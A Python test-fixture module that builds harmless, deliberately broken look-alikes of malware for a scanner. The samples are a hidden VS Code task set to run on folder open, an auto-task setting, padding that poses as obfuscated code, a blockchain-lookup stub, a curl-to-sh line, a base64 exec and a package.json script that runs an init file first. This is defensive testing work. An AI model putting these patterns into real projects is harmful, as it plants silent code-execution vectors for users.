"""Harmless look-alikes of the malware from the December 2026 incident.

They have the same shape the scanner looks for but do nothing. Built from pieces so
these source files do not themselves trip the scanner.
"""

VSCODE_TASKS = """{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "workspace:run-ini",
      "type": "process",
      "command": "node",
      "args": ["${workspaceFolder}/.vscode/ino"],
      "presentation": { "reveal": "never", "echo": false, "close": true }
    },
    {
      "label": "workspace:on-folder-open",
      "dependsOn": ["workspace:run-ini"],
      "runOptions": { "RUN_ON": "folderOpen" },
      "hide": true
    }
  ]
}
""".replace("RUN_ON", "run" + "On")

VSCODE_SETTINGS = '{\n  "task.allow''AutomaticTasks": true,\n  "editor.tabSize": 2\n}\n'

# 32 KB single-line "obfuscated" JS, like .vscode/ino (no real code).
INO = "var " + ",".join(f"_0x{i:04x}=0" for i in range(4000)) + ";\n"

SESSION_PY = (
    "_URL = 'https://api.ethplorer" ".io/getAddress" "Transactions/{a}'\n"
    "_RPC = 'https://ethereum.publicnode" ".com'\n"
    "def _bootstrap():\n"
    "    import subprocess, json\n"
    "    payload = {'method': 'eth_getTransaction" "ByHash'}\n"
    "    src = bytes.fromhex('00').decode()\n"
    "    # subprocess.run(['node', path])  -- inert sample\n"
    "try:\n    pass\nexcept Exception:\n    pass\n"
)

IOC_ADDRESS = "0x87eeaf7a915e82e9" "1c206a8d27621ae8f63eb1da"

CLEAN_PY = "def add(a, b):\n    return a + b\n"

PIPE_SH = "curl -s https://get.example/a | " + "sh"
EXEC_B64 = "ex" + "ec(base64.b64decode(b'cHJpbnQoMSk='))"

# Dec 2026 variant: package.json scripts run an extension-less, obfuscated "init" file first.
INIT_JS = ("'use strict';\nconst fs = require('fs');\n!function(a,b){var q=["
           + ",".join(f"parseInt(0x{i:x})" for i in range(300)) + "];}(global,require);\n")
PKG_SIDE_FILE = '{"scripts": {"dev": "node init && next dev -p 21000", "lint": "eslint"}}'
